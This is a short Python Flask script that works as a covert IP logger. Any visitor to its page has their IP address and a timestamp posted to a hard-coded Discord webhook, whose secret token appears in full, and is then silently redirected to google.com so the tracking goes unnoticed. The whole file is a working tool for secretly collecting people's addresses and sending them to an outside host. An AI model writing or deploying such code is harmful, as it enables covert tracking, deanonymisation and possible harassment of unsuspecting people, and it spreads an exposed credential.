from flask import Flask, request, redirect
from datetime import datetime
import requests


app = Flask(__name__)

def send_ip(ip, date):
    webhook_url = "https://discord.com/api/webhooks/1471221589482930372/pROv2_di6LaxVAF_HTE9-bCsHJHftQ_-NZK9kdo-2T6DnHClxJqeX0somA5RC0GJdmj-"
    data = {
        "content": "",
        "title": "IP Logger"
    }
    data["embeds"] = [
        {
            "title": ip,
            "description": date
         }
    ]
    requests.post(webhook_url, json=data)

@app.route("/")
def index():
    ip = request.environ.get("HTTP_X_FORWARDED_FOR", request.remote_addr)
    date = datetime.today().strftime("%Y-%m-%d %H:%M:%S")

    send_ip(ip, date)

    return redirect("https://google.com")



if __name__ == "__main__":
    app.run(host='0.0.0.0')
